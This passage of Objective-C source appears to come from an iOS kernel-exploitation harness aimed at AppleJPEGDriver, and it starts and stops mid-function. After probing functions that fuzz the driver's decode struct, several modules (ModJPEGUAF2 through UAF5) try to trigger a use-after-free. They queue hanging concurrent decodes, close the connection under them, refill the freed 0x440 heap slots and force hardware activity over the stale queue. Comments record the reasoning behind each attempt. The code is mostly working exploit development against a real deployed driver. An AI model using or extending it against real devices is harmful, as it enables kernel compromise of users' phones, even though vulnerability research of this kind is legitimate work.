            in.subsampling = 3; in.inSize = (uint32_t)jbig.length;
            in.outSize = 2048 * 2048 * 4;
            call("dest 16x16 for a 2048x2048 decode", in);
        }
        if (s) CFRelease(s);
        if (d) CFRelease(d);
    }

    // 5. concurrent sync decodes - saturate the codec pool
    {
        IOSurfaceRef s = jpegMakeSrc(jbig);
        IOSurfaceRef d = jpegMakeDst(2048, 2048);
        if (s && d) {
            uint32_t sID = IOSurfaceGetID(s), dID = IOSurfaceGetID(d);
            const int NT = 8, NI = 4;
            __block int ok = 0, bad = 0;
            __block uint64_t maxms = 0;
            dispatch_group_t g = dispatch_group_create();
            for (int t = 0; t < NT; t++) {
                dispatch_group_async(g,
                    dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
                    for (int i = 0; i < NI; i++) {
                        JPEGIOStruct in; memset(&in, 0, sizeof in);
                        in.sourceID = sID; in.destID = dID;
                        in.width = 2048; in.height = 2048;
                        in.outWidth = 2048; in.outHeight = 2048;
                        in.subsampling = 3; in.inSize = (uint32_t)jbig.length;
                        in.outSize = 2048 * 2048 * 4;
                        JPEGIOStruct o; size_t os = sizeof o;
                        uint64_t t0 = clock_gettime_nsec_np(CLOCK_MONOTONIC);
                        kern_return_t kr = IOConnectCallStructMethod(c, 1, &in,
                            sizeof in, &o, &os);
                        uint64_t dt = (clock_gettime_nsec_np(CLOCK_MONOTONIC) - t0)
                                      / 1000000ULL;
                        if (kr == KERN_SUCCESS) __sync_fetch_and_add(&ok, 1);
                        else __sync_fetch_and_add(&bad, 1);
                        if (dt > maxms) __sync_fetch_and_add(&maxms, dt);
                    }
                });
            }
            dispatch_group_wait(g, dispatch_time(DISPATCH_TIME_NOW, 120 * NSEC_PER_SEC));
            [out appendFormat:@"concurrent %d threads x %d sync decodes: ok=%d bad=%d max=%llu ms\n",
                NT, NI, ok, bad, (unsigned long long)maxms];
        }
        if (s) CFRelease(s);
        if (d) CFRelease(d);
    }

    IOServiceClose(c);
    [out appendString:@"stall hunt done\n"];
    return out;
}

NSString *ModJPEGSyncProbe(void) {
    NSMutableString *out = [NSMutableString string];
    io_connect_t c = 0;
    int r = openUserClient("AppleJPEGDriver", 0, &c);
    if (r != 0) { [out appendFormat:@"AppleJPEGDriver: not openable (kr=%#x)\n", r]; return out; }

    const uint32_t W = 64, H = 64;
    UIGraphicsBeginImageContext(CGSizeMake(W, H));
    [[UIColor redColor] setFill];
    UIRectFill(CGRectMake(0, 0, W, H));
    UIImage *im = UIGraphicsGetImageFromCurrentImageContext();
    UIGraphicsEndImageContext();
    NSData *jpeg = UIImageJPEGRepresentation(im, 0.9);
    if (!jpeg) { [out appendString:@"JPEG generation failed\n"]; IOServiceClose(c); return out; }
    IOSurfaceRef src = jpegMakeSrc(jpeg);
    IOSurfaceRef dst = jpegMakeDst(W, H);
    if (!src || !dst) {
        [out appendFormat:@"surface creation failed\n"];
        if (src) CFRelease(src);
        if (dst) CFRelease(dst);
        IOServiceClose(c);
        return out;
    }
    uint32_t srcID = IOSurfaceGetID(src), dstID = IOSurfaceGetID(dst);
    [out appendFormat:@"src=%u dst=%u jpeg=%lu B\n", srcID, dstID,
        (unsigned long)jpeg.length];

    // helper: one call with a caller-chosen struct, timed
    void (^call)(const char *, JPEGIOStruct) = ^(const char *label, JPEGIOStruct in) {
        JPEGIOStruct o; size_t os = sizeof o;
        uint64_t t0 = clock_gettime_nsec_np(CLOCK_MONOTONIC);
        kern_return_t kr = IOConnectCallStructMethod(c, 1, &in, sizeof in, &o, &os);
        uint64_t dt = clock_gettime_nsec_np(CLOCK_MONOTONIC) - t0;
        [out appendFormat:@"%-46s kr=%#x out=%zu B %llu ms\n",
            label, kr, os, (unsigned long long)(dt / 1000000ULL)];
    };

    // 1. the variable that matters: asyncToken
    JPEGIOStruct base;
    memset(&base, 0, sizeof base);
    base.sourceID = srcID; base.destID = dstID;
    base.width = W; base.height = H; base.outWidth = W; base.outHeight = H;
    base.subsampling = 3; base.asyncToken = 0x4141;
    call("token=0x4141 (known kr=0)", base);
    base.asyncToken = 0;
    call("token=0, inSize=0", base);

    // 2. inSize variants on the sync path
    base.inSize = (uint32_t)jpeg.length;
    call("token=0, inSize=jpeg.length", base);
    base.inSize = W * H;
    call("token=0, inSize=W*H", base);
    base.inSize = W * H * 4;
    call("token=0, inSize=W*H*4", base);
    base.inSize = 7;
    call("token=0, inSize=7", base);
    base.inSize = 0;

    // 3. outSize variants
    base.outSize = W * H * 4;
    call("token=0, outSize=W*H*4", base);
    base.outSize = 7;
    call("token=0, outSize=7", base);
    base.outSize = 0;
    call("token=0, outSize=0", base);
    base.outSize = W * H * 4;

    // 4. subsampling
    const uint32_t subs[] = {0, 1, 2, 3, 4, 5};
    for (int i = 0; i < 6; i++) {
        base.subsampling = subs[i];
        call([[NSString stringWithFormat:@"token=0, subsampling=%u", subs[i]]
              UTF8String], base);
    }
    base.subsampling = 3;

    // 5. flags (bit0 = progressive)
    for (int f = 1; f <= 4; f <<= 1) {
        base.flags = (uint8_t)f;
        call([[NSString stringWithFormat:@"token=0, flags=%d", f] UTF8String], base);
    }
    base.flags = 0;

    // 6. codecID
    for (int k = 0; k < 4; k++) {
        base.codecID = (uint32_t)k;
        call([[NSString stringWithFormat:@"token=0, codecID=%d", k] UTF8String], base);
    }
    base.codecID = 0;

    // 7. outWidth/outHeight zeroed (the fast-path check)
    base.outWidth = 0; base.outHeight = 0;
    call("token=0, outW/H=0", base);
    base.outWidth = W; base.outHeight = H;

    // 8. xy offsets
    base.xOffset = 0; base.yOffset = 0;
    call("token=0, xyOffset=0", base);

    // 9. widths/heights that cannot complete - a decode that can never finish
    //    is exactly what makes the 10s timeout path fire
    base.width = 1; base.height = 1;
    base.outWidth = 1; base.outHeight = 1;
    call("token=0, 1x1", base);
    base.width = 0xffff; base.height = 0xffff;
    base.outWidth = 0xffff; base.outHeight = 0xffff;
    call("token=0, 65535x65535 (overflow)", base);
    base.width = 0x7fffffff; base.height = 0x7fffffff;
    base.outWidth = 0x7fffffff; base.outHeight = 0x7fffffff;
    call("token=0, 0x7fffffff sq (overflow)", base);

    // 10. and the same with the token set, to see if async ignores these
    base.asyncToken = 0x4141;
    call("token=0x4141, 0x7fffffff sq (overflow)", base);

    CFRelease(src); CFRelease(dst);
    IOServiceClose(c);
    [out appendString:@"sync probe done\n"];
    return out;
}

// ---- the UAF with the stall we actually found ------------------------------
// The stall hunt found the missing trigger: eight threads of concurrent SYNC
// decodes on one connection produced max=120015 ms - a call that never
// returned - with ok=0 and 11 errors out of 32.  So concurrent sync decodes
// saturate the codec pool and the requests sit in the per-codec vector.
//
// That is exactly the state the bug needs:
//   queue_io_gated pushes (req + 0x78) into the vector at driver self+192
//   -> close the connection while they are queued
//   -> the requests are freed but their nodes stay in the vector
//   -> a later HW completion walks the stale queue: req2 = *(node + 8)
// and on the A14 there is no MTE, so that read succeeds instead of faulting.
//
// Recipe: queue N sync decodes that hang, close the connection under them,
// reclaim the freed 0x440 slots with fresh requests, then force HW activity.
// Everything is logged to Documents/jpeguaf.log as it happens, because a panic
// kills the streamed stdout but not the file.
NSString *ModJPEGUAF2(void) {
    NSMutableString *out = [NSMutableString string];
    [@"" writeToFile:jpegUAFFile() atomically:YES
             encoding:NSUTF8StringEncoding error:nil];

    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault,
                        IOServiceNameMatching("AppleJPEGDriver"));
    if (!svc) svc = IOServiceGetMatchingService(kIOMainPortDefault,
                        IOServiceMatching("AppleJPEGDriver"));
    if (!svc) { [out appendString:@"AppleJPEGDriver: service not found\n"]; return out; }

    const uint32_t W = 2048, H = 2048;
    UIGraphicsBeginImageContext(CGSizeMake(W, H));
    [[UIColor redColor] setFill];
    UIRectFill(CGRectMake(0, 0, W, H));
    UIImage *im = UIGraphicsGetImageFromCurrentImageContext();
    UIGraphicsEndImageContext();
    NSData *jpeg = UIImageJPEGRepresentation(im, 0.9);
    if (!jpeg) { [out appendString:@"JPEG generation failed\n"]; IOObjectRelease(svc); return out; }
    IOSurfaceRef src = jpegMakeSrc(jpeg), dst = jpegMakeDst(W, H);
    if (!src || !dst) {
        [out appendFormat:@"surface creation failed\n"];
        if (src) CFRelease(src);
        if (dst) CFRelease(dst);
        IOObjectRelease(svc);
        return out;
    }
    uint32_t sID = IOSurfaceGetID(src), dID = IOSurfaceGetID(dst);
    NSString *hdr = [NSString stringWithFormat:@"src=%u dst=%u jpeg=%lu B",
                     sID, dID, (unsigned long)jpeg.length];
    jpegUAFFlog(hdr); [out appendFormat:@"%@\n", hdr];

    const int NT = 8, NI = 4;          // the combination that stalled
    const int ROUNDS = 5;

    for (int round = 0; round < ROUNDS; round++) {
        NSString *rl = [NSString stringWithFormat:@"--- round %d ---", round];
        jpegUAFFlog(rl); [out appendFormat:@"%@\n", rl];

        // ---- victim: queue sync decodes that hang ----
        io_connect_t victim = 0;
        if (IOServiceOpen(svc, mach_task_self(), 0, &victim) != KERN_SUCCESS || !victim) {
            jpegUAFFlog(@"victim open failed"); continue;
        }
        __block int hung = 0, returned = 0, errs = 0;
        dispatch_group_t g = dispatch_group_create();
        for (int t = 0; t < NT; t++) {
            dispatch_group_async(g,
                dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
                for (int i = 0; i < NI; i++) {
                    JPEGIOStruct in, o; memset(&in, 0, sizeof in);
                    in.sourceID = sID; in.destID = dID;
                    in.width = W; in.height = H;
                    in.outWidth = W; in.outHeight = H;
                    in.subsampling = 3; in.inSize = (uint32_t)jpeg.length;
                    in.outSize = W * H * 4;
                    size_t os = sizeof o;
                    kern_return_t kr = IOConnectCallStructMethod(victim, 1,
                        &in, sizeof in, &o, &os);
                    if (kr == KERN_SUCCESS) __sync_fetch_and_add(&returned, 1);
                    else if (kr == 0xe00002c2 || kr == 0xe00002d1 ||
                             kr == 0xe00002bc) __sync_fetch_and_add(&errs, 1);
                    else __sync_fetch_and_add(&hung, 1);
                }
            });
        }
        // let them queue
        usleep(3000000);
        NSString *ql = [NSString stringWithFormat:
            @"queued: returned=%d errs=%d other=%d (of %d)",
            returned, errs, hung, NT * NI];
        jpegUAFFlog(ql); [out appendFormat:@"%@\n", ql];

        // ---- close under them: frees the requests, nodes stay queued ----
        IOServiceClose(victim);
        jpegUAFFlog(@"victim closed under the queued requests");
        usleep(500000);

        // ---- reclaim: fresh requests reuse the freed 0x440 slots ----
        int reclaimed = 0;
        for (int k = 0; k < 20; k++) {
            io_connect_t rc = 0;
            if (IOServiceOpen(svc, mach_task_self(), 0, &rc) != KERN_SUCCESS || !rc) continue;
            for (int j = 0; j < 5; j++) {
                if (jpegAsyncDecode(rc, sID, dID, W, H, 0x7A00 + j) == KERN_SUCCESS)
                    reclaimed++;
            }
            IOServiceClose(rc);
        }
        NSString *rl2 = [NSString stringWithFormat:@"reclaimed=%d async requests", reclaimed];
        jpegUAFFlog(rl2); [out appendFormat:@"%@\n", rl2];

        // ---- force HW activity so the stale queue is walked ----
        for (int k = 0; k < 4; k++) {
            io_connect_t fc = 0;
            if (IOServiceOpen(svc, mach_task_self(), 0, &fc) != KERN_SUCCESS || !fc) continue;
            JPEGIOStruct in, o; memset(&in, 0, sizeof in);
            in.sourceID = sID; in.destID = dID;
            in.width = 64; in.height = 64; in.outWidth = 64; in.outHeight = 64;
            in.subsampling = 3; in.inSize = 913; in.outSize = 64 * 64 * 4;
            size_t os = sizeof o;
            kern_return_t kr = IOConnectCallStructMethod(fc, 1, &in, sizeof in, &o, &os);
            jpegUAFFlog([NSString stringWithFormat:@"force HW: kr=%#x", kr]);
            IOServiceClose(fc);
        }

        // let the group finish (it will not, if calls are still hung)
        dispatch_group_wait(g, dispatch_time(DISPATCH_TIME_NOW, 15 * NSEC_PER_SEC));
        BOOL healthy = jpegHealth(svc);
        NSString *hl = [NSString stringWithFormat:@"driver %@",
                        healthy ? @"OK" : @"BROKEN"];
        jpegUAFFlog(hl); [out appendFormat:@"%@\n", hl];
        if (!healthy) break;
    }

    IOObjectRelease(svc);
    CFRelease(src); CFRelease(dst);
    NSString *fin = [NSString stringWithFormat:@"uaf2 done, log: %@", jpegUAFFile()];
    jpegUAFFlog(fin); [out appendFormat:@"%@\n", fin];
    return out;
}

// ---- break a codec FIRST, then queue sync decodes under it -----------------
// Round 2 did not reproduce the stall: all 32 concurrent sync decodes returned
// (returned=32 errs=0) where the stall hunt had hung for 120 s.  The difference
// is ORDER: in the stall hunt the concurrent decodes came AFTER the garbage and
// truncated-JPEG probes, which answered 0xe00002d1.  A decode that is accepted
// and then cannot complete is what leaves a codec with a dangling setup pointer,
// and only then do the following sync decodes block on it.
//
// So this module runs the breaker first, and reports the timing of the
// concurrent decodes both with and without it, so the dependency is measured
// rather than assumed.
NSString *ModJPEGUAF3(void) {
    NSMutableString *out = [NSMutableString string];
    [@"" writeToFile:jpegUAFFile() atomically:YES
             encoding:NSUTF8StringEncoding error:nil];

    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault,
                        IOServiceNameMatching("AppleJPEGDriver"));
    if (!svc) svc = IOServiceGetMatchingService(kIOMainPortDefault,
                        IOServiceMatching("AppleJPEGDriver"));
    if (!svc) { [out appendString:@"AppleJPEGDriver: service not found\n"]; return out; }

    const uint32_t W = 2048, H = 2048;
    UIGraphicsBeginImageContext(CGSizeMake(W, H));
    [[UIColor redColor] setFill];
    UIRectFill(CGRectMake(0, 0, W, H));
    UIImage *im = UIGraphicsGetImageFromCurrentImageContext();
    UIGraphicsEndImageContext();
    NSData *jpeg = UIImageJPEGRepresentation(im, 0.9);
    if (!jpeg) { [out appendString:@"JPEG generation failed\n"]; IOObjectRelease(svc); return out; }

    // a source surface whose contents are NOT a JPEG
    size_t n = (jpeg.length + 0x3FFF) & ~0x3FFFUL;
    NSDictionary *gprops = @{
        (id)kIOSurfaceWidth: @(n), (id)kIOSurfaceHeight: @1,
        (id)kIOSurfaceBytesPerElement: @1, (id)kIOSurfacePixelFormat: @0x20202020};
    IOSurfaceRef gsrc = IOSurfaceCreate((__bridge CFDictionaryRef)gprops);
    IOSurfaceRef dst = jpegMakeDst(W, H);
    if (!gsrc || !dst) {
        [out appendString:@"surface creation failed\n"];
        if (gsrc) CFRelease(gsrc);
        if (dst) CFRelease(dst);
        IOObjectRelease(svc);
        return out;
    }
    IOSurfaceLock(gsrc, 0, NULL);
    memset(IOSurfaceGetBaseAddress(gsrc), 0x41, jpeg.length);
    IOSurfaceUnlock(gsrc, 0, NULL);
    uint32_t gID = IOSurfaceGetID(gsrc), dID = IOSurfaceGetID(dst);
    NSString *hdr = [NSString stringWithFormat:@"gsrc=%u dst=%u jpeg=%lu B",
                     gID, dID, (unsigned long)jpeg.length];
    jpegUAFFlog(hdr); [out appendFormat:@"%@\n", hdr];

    const int NT = 8, NI = 4;

    // Run the same concurrent burst twice: once on a clean driver, once after
    // the breaker, and report the timing of each so the dependency is measured.
    for (int variant = 0; variant < 2; variant++) {
        BOOL breaker = (variant == 1);
        NSString *vl = [NSString stringWithFormat:
                        @"--- variant %d (%@) ---", variant,
                        breaker ? @"codec broken first" : @"clean driver"];
        jpegUAFFlog(vl); [out appendFormat:@"%@\n", vl];

        if (breaker) {
            for (int k = 0; k < 4; k++) {
                io_connect_t bc = 0;
                if (IOServiceOpen(svc, mach_task_self(), 0, &bc) != KERN_SUCCESS || !bc) continue;
                JPEGIOStruct in, o; memset(&in, 0, sizeof in);
                in.sourceID = gID; in.destID = dID;
                in.width = W; in.height = H; in.outWidth = W; in.outHeight = H;
                in.subsampling = 3; in.inSize = (uint32_t)jpeg.length;
                in.outSize = W * H * 4;
                size_t os = sizeof o;
                kern_return_t kr = IOConnectCallStructMethod(bc, 1, &in,
                    sizeof in, &o, &os);
                jpegUAFFlog([NSString stringWithFormat:@"breaker %d: kr=%#x", k, kr]);
                IOServiceClose(bc);
            }
            usleep(500000);
        }

        io_connect_t victim = 0;
        if (IOServiceOpen(svc, mach_task_self(), 0, &victim) != KERN_SUCCESS || !victim) {
            jpegUAFFlog(@"victim open failed"); continue;
        }
        __block int okc = 0, errc = 0, otherc = 0;
        __block uint64_t maxms = 0;
        dispatch_group_t g = dispatch_group_create();
        for (int t = 0; t < NT; t++) {
            dispatch_group_async(g,
                dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
                for (int i = 0; i < NI; i++) {
                    JPEGIOStruct in, o; memset(&in, 0, sizeof in);
                    in.sourceID = gID; in.destID = dID;   // the bad source
                    in.width = W; in.height = H;
                    in.outWidth = W; in.outHeight = H;
                    in.subsampling = 3; in.inSize = (uint32_t)jpeg.length;
                    in.outSize = W * H * 4;
                    size_t os = sizeof o;
                    uint64_t t0 = clock_gettime_nsec_np(CLOCK_MONOTONIC);
                    kern_return_t kr = IOConnectCallStructMethod(victim, 1,
                        &in, sizeof in, &o, &os);
                    uint64_t dt = (clock_gettime_nsec_np(CLOCK_MONOTONIC) - t0)
                                  / 1000000ULL;
                    if (kr == KERN_SUCCESS) __sync_fetch_and_add(&okc, 1);
                    else if (kr == 0xe00002c2 || kr == 0xe00002d1 ||
                             kr == 0xe00002bc) __sync_fetch_and_add(&errc, 1);
                    else __sync_fetch_and_add(&otherc, 1);
                    if (dt > maxms) __sync_fetch_and_add(&maxms, dt);
                }
            });
        }
        usleep(5000000);           // let them queue
        NSString *ql = [NSString stringWithFormat:
            @"queued so far: ok=%d errs=%d other=%d max=%llu ms",
            okc, errc, otherc, (unsigned long long)maxms];
        jpegUAFFlog(ql); [out appendFormat:@"%@\n", ql];

        // close under the queued requests
        IOServiceClose(victim);
        jpegUAFFlog(@"victim closed under the queued requests");
        usleep(500000);

        // reclaim the freed 0x440 slots
        int reclaimed = 0;
        for (int k = 0; k < 20; k++) {
            io_connect_t rc = 0;
            if (IOServiceOpen(svc, mach_task_self(), 0, &rc) != KERN_SUCCESS || !rc) continue;
            for (int j = 0; j < 5; j++) {
                if (jpegAsyncDecode(rc, gID, dID, W, H, 0x7B00 + j) == KERN_SUCCESS)
                    reclaimed++;
            }
            IOServiceClose(rc);
        }
        NSString *rl = [NSString stringWithFormat:@"reclaimed=%d", reclaimed];
        jpegUAFFlog(rl); [out appendFormat:@"%@\n", rl];

        // force HW activity
        for (int k = 0; k < 4; k++) {
            io_connect_t fc = 0;
            if (IOServiceOpen(svc, mach_task_self(), 0, &fc) != KERN_SUCCESS || !fc) continue;
            JPEGIOStruct in, o; memset(&in, 0, sizeof in);
            in.sourceID = gID; in.destID = dID;
            in.width = 64; in.height = 64; in.outWidth = 64; in.outHeight = 64;
            in.subsampling = 3; in.inSize = 913; in.outSize = 64 * 64 * 4;
            size_t os = sizeof o;
            kern_return_t kr = IOConnectCallStructMethod(fc, 1, &in, sizeof in, &o, &os);
            jpegUAFFlog([NSString stringWithFormat:@"force HW: kr=%#x", kr]);
            IOServiceClose(fc);
        }

        dispatch_group_wait(g, dispatch_time(DISPATCH_TIME_NOW, 20 * NSEC_PER_SEC));
        NSString *fl = [NSString stringWithFormat:
            @"final: ok=%d errs=%d other=%d max=%llu ms",
            okc, errc, otherc, (unsigned long long)maxms];
        jpegUAFFlog(fl); [out appendFormat:@"%@\n", fl];
        BOOL healthy = jpegHealth(svc);
        jpegUAFFlog([NSString stringWithFormat:@"driver %@",
                     healthy ? @"OK" : @"BROKEN"]);
        [out appendFormat:@"driver %@\n", healthy ? @"OK" : @"BROKEN"];
        if (!healthy) break;
    }

    IOObjectRelease(svc);
    CFRelease(gsrc); CFRelease(dst);
    NSString *fin = [NSString stringWithFormat:@"uaf3 done, log: %@", jpegUAFFile()];
    jpegUAFFlog(fin); [out appendFormat:@"%@\n", fin];
    return out;
}

// ---- the one combination not yet tried -------------------------------------
// Round 3 disproved the codec-breaker hypothesis as it was built: both the
// clean driver and the broken-codec variant answered identically
// (errs=32, max=3-5 ms).  But the burst used the GARBAGE source, which the
// driver rejects instantly with 0xe00002d1 - so nothing ever queued behind
// anything.  The stall hunt's 120 s hang used the REAL 2048x2048 JPEG.
//
// So the untried combination is: break a codec with garbage decodes on a
// separate connection, THEN fire the concurrent burst at the REAL JPEG source,
// so the requests queue behind a codec that cannot finish them.
NSString *ModJPEGUAF4(void) {
    NSMutableString *out = [NSMutableString string];
    [@"" writeToFile:jpegUAFFile() atomically:YES
             encoding:NSUTF8StringEncoding error:nil];

    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault,
                        IOServiceNameMatching("AppleJPEGDriver"));
    if (!svc) svc = IOServiceGetMatchingService(kIOMainPortDefault,
                        IOServiceMatching("AppleJPEGDriver"));
    if (!svc) { [out appendString:@"AppleJPEGDriver: service not found\n"]; return out; }

    const uint32_t W = 2048, H = 2048;
    UIGraphicsBeginImageContext(CGSizeMake(W, H));
    [[UIColor redColor] setFill];
    UIRectFill(CGRectMake(0, 0, W, H));
    UIImage *im = UIGraphicsGetImageFromCurrentImageContext();
    UIGraphicsEndImageContext();
    NSData *jpeg = UIImageJPEGRepresentation(im, 0.9);
    if (!jpeg) { [out appendString:@"JPEG generation failed\n"]; IOObjectRelease(svc); return out; }

    IOSurfaceRef rsrc = jpegMakeSrc(jpeg);      // the REAL JPEG
    IOSurfaceRef dst  = jpegMakeDst(W, H);
    size_t n = (jpeg.length + 0x3FFF) & ~0x3FFFUL;
    NSDictionary *gprops = @{
        (id)kIOSurfaceWidth: @(n), (id)kIOSurfaceHeight: @1,
        (id)kIOSurfaceBytesPerElement: @1, (id)kIOSurfacePixelFormat: @0x20202020};
    IOSurfaceRef gsrc = IOSurfaceCreate((__bridge CFDictionaryRef)gprops);
    if (!rsrc || !dst || !gsrc) {
        [out appendString:@"surface creation failed\n"];
        if (rsrc) CFRelease(rsrc);
        if (dst) CFRelease(dst);
        if (gsrc) CFRelease(gsrc);
        IOObjectRelease(svc);
        return out;
    }
    IOSurfaceLock(gsrc, 0, NULL);
    memset(IOSurfaceGetBaseAddress(gsrc), 0x41, jpeg.length);
    IOSurfaceUnlock(gsrc, 0, NULL);
    uint32_t rID = IOSurfaceGetID(rsrc), gID = IOSurfaceGetID(gsrc);
    uint32_t dID = IOSurfaceGetID(dst);
    NSString *hdr = [NSString stringWithFormat:@"rsrc=%u gsrc=%u dst=%u jpeg=%lu B",
                     rID, gID, dID, (unsigned long)jpeg.length];
    jpegUAFFlog(hdr); [out appendFormat:@"%@\n", hdr];

    const int NT = 8, NI = 4;

    for (int variant = 0; variant < 2; variant++) {
        BOOL breaker = (variant == 1);
        NSString *vl = [NSString stringWithFormat:@"--- variant %d (%@) ---",
                        variant, breaker ? @"codec broken, burst at REAL jpeg"
                                        : @"clean driver, burst at REAL jpeg"];
        jpegUAFFlog(vl); [out appendFormat:@"%@\n", vl];

        if (breaker) {
            for (int k = 0; k < 4; k++) {
                io_connect_t bc = 0;
                if (IOServiceOpen(svc, mach_task_self(), 0, &bc) != KERN_SUCCESS || !bc) continue;
                JPEGIOStruct in, o; memset(&in, 0, sizeof in);
                in.sourceID = gID; in.destID = dID;
                in.width = W; in.height = H; in.outWidth = W; in.outHeight = H;
                in.subsampling = 3; in.inSize = (uint32_t)jpeg.length;
                in.outSize = W * H * 4;
                size_t os = sizeof o;
                kern_return_t kr = IOConnectCallStructMethod(bc, 1, &in,
                    sizeof in, &o, &os);
                jpegUAFFlog([NSString stringWithFormat:@"breaker %d: kr=%#x", k, kr]);
                IOServiceClose(bc);
            }
            usleep(500000);
        }

        io_connect_t victim = 0;
        if (IOServiceOpen(svc, mach_task_self(), 0, &victim) != KERN_SUCCESS || !victim) {
            jpegUAFFlog(@"victim open failed"); continue;
        }
        __block int okc = 0, errc = 0, otherc = 0;
        __block uint64_t maxms = 0;
        dispatch_group_t g = dispatch_group_create();
        for (int t = 0; t < NT; t++) {
            dispatch_group_async(g,
                dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
                for (int i = 0; i < NI; i++) {
                    JPEGIOStruct in, o; memset(&in, 0, sizeof in);
                    in.sourceID = rID; in.destID = dID;   // the REAL JPEG
                    in.width = W; in.height = H;
                    in.outWidth = W; in.outHeight = H;
                    in.subsampling = 3; in.inSize = (uint32_t)jpeg.length;
                    in.outSize = W * H * 4;
                    size_t os = sizeof o;
                    uint64_t t0 = clock_gettime_nsec_np(CLOCK_MONOTONIC);
                    kern_return_t kr = IOConnectCallStructMethod(victim, 1,
                        &in, sizeof in, &o, &os);
                    uint64_t dt = (clock_gettime_nsec_np(CLOCK_MONOTONIC) - t0)
                                  / 1000000ULL;
                    if (kr == KERN_SUCCESS) __sync_fetch_and_add(&okc, 1);
                    else if (kr == 0xe00002c2 || kr == 0xe00002d1 ||
                             kr == 0xe00002bc) __sync_fetch_and_add(&errc, 1);
                    else __sync_fetch_and_add(&otherc, 1);
                    if (dt > maxms) __sync_fetch_and_add(&maxms, dt);
                }
            });
        }
        usleep(6000000);
        NSString *ql = [NSString stringWithFormat:
            @"queued so far: ok=%d errs=%d other=%d max=%llu ms",
            okc, errc, otherc, (unsigned long long)maxms];
        jpegUAFFlog(ql); [out appendFormat:@"%@\n", ql];

        IOServiceClose(victim);
        jpegUAFFlog(@"victim closed under the queued requests");
        usleep(500000);

        int reclaimed = 0;
        for (int k = 0; k < 20; k++) {
            io_connect_t rc = 0;
            if (IOServiceOpen(svc, mach_task_self(), 0, &rc) != KERN_SUCCESS || !rc) continue;
            for (int j = 0; j < 5; j++) {
                if (jpegAsyncDecode(rc, rID, dID, W, H, 0x7C00 + j) == KERN_SUCCESS)
                    reclaimed++;
            }
            IOServiceClose(rc);
        }
        NSString *rl = [NSString stringWithFormat:@"reclaimed=%d", reclaimed];
        jpegUAFFlog(rl); [out appendFormat:@"%@\n", rl];

        for (int k = 0; k < 4; k++) {
            io_connect_t fc = 0;
            if (IOServiceOpen(svc, mach_task_self(), 0, &fc) != KERN_SUCCESS || !fc) continue;
            JPEGIOStruct in, o; memset(&in, 0, sizeof in);
            in.sourceID = rID; in.destID = dID;
            in.width = 64; in.height = 64; in.outWidth = 64; in.outHeight = 64;
            in.subsampling = 3; in.inSize = 913; in.outSize = 64 * 64 * 4;
            size_t os = sizeof o;
            kern_return_t kr = IOConnectCallStructMethod(fc, 1, &in, sizeof in, &o, &os);
            jpegUAFFlog([NSString stringWithFormat:@"force HW: kr=%#x", kr]);
            IOServiceClose(fc);
        }

        dispatch_group_wait(g, dispatch_time(DISPATCH_TIME_NOW, 25 * NSEC_PER_SEC));
        NSString *fl = [NSString stringWithFormat:
            @"final: ok=%d errs=%d other=%d max=%llu ms",
            okc, errc, otherc, (unsigned long long)maxms];
        jpegUAFFlog(fl); [out appendFormat:@"%@\n", fl];
        BOOL healthy = jpegHealth(svc);
        jpegUAFFlog([NSString stringWithFormat:@"driver %@",
                     healthy ? @"OK" : @"BROKEN"]);
        [out appendFormat:@"driver %@\n", healthy ? @"OK" : @"BROKEN"];
        if (!healthy) break;
    }

    IOObjectRelease(svc);
    CFRelease(rsrc); CFRelease(gsrc); CFRelease(dst);
    NSString *fin = [NSString stringWithFormat:@"uaf4 done, log: %@", jpegUAFFile()];
    jpegUAFFlog(fin); [out appendFormat:@"%@\n", fin];
    return out;
}

// ---- breaker and burst on the SAME connection ------------------------------
// Rounds 3 and 4 both came back clean (ok=32, max 34-57 ms) while the stall
// hunt hung for 120 s.  Comparing the shapes, the remaining difference is the
// CONNECTION: the stall hunt opened ONE connection at the start of the module,
// ran the garbage and truncated probes on it, and then fired the concurrent
// burst on that same connection.  Rounds 3 and 4 put the breaker on a separate
// connection and the burst on a fresh one.
//
// So the untried combination is: garbage decodes and the concurrent real-JPEG
// burst on one and the same connection, then close it under the queued
// requests.
NSString *ModJPEGUAF5(void) {
    NSMutableString *out = [NSMutableString string];
    [@"" writeToFile:jpegUAFFile() atomically:YES
             encoding:NSUTF8StringEncoding error:nil];

    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault,
                        IOServiceNameMatching("AppleJPEGDriver"));
    if (!svc) svc = IOServiceGetMatchingService(kIOMainPortDefault,
                        IOServiceMatching("AppleJPEGDriver"));
    if (!svc) { [out appendString:@"AppleJPEGDriver: service not found\n"]; return out; }

    const uint32_t W = 2048, H = 2048;
    UIGraphicsBeginImageContext(CGSizeMake(W, H));
    [[UIColor redColor] setFill];
    UIRectFill(CGRectMake(0, 0, W, H));
    UIImage *im = UIGraphicsGetImageFromCurrentImageContext();
    UIGraphicsEndImageContext();
    NSData *jpeg = UIImageJPEGRepresentation(im, 0.9);
    if (!jpeg) { [out appendString:@"JPEG generation failed\n"]; IOObjectRelease(svc); return out; }

    IOSurfaceRef rsrc = jpegMakeSrc(jpeg);
    IOSurfaceRef dst  = jpegMakeDst(W, H);
    size_t n = (jpeg.length + 0x3FFF) & ~0x3FFFUL;
    NSDictionary *gprops = @{
        (id)kIOSurfaceWidth: @(n), (id)kIOSurfaceHeight: @1,
        (id)kIOSurfaceBytesPerElement: @1, (id)kIOSurfacePixelFormat: @0x20202020};
    IOSurfaceRef gsrc = IOSurfaceCreate((__bridge CFDictionaryRef)gprops);
    if (!rsrc || !dst || !gsrc) {
        [out appendString:@"surface creation failed\n"];
        if (rsrc) CFRelease(rsrc);
        if (dst) CFRelease(dst);
        if (gsrc) CFRelease(gsrc);
        IOObjectRelease(svc);
        return out;
    }
    IOSurfaceLock(gsrc, 0, NULL);
    memset(IOSurfaceGetBaseAddress(gsrc), 0x41, jpeg.length);
    IOSurfaceUnlock(gsrc, 0, NULL);
    uint32_t rID = IOSurfaceGetID(rsrc), gID = IOSurfaceGetID(gsrc);
    uint32_t dID = IOSurfaceGetID(dst);
    NSString *hdr = [NSString stringWithFormat:@"rsrc=%u gsrc=%u dst=%u jpeg=%lu B",
                     rID, gID, dID, (unsigned long)jpeg.length];
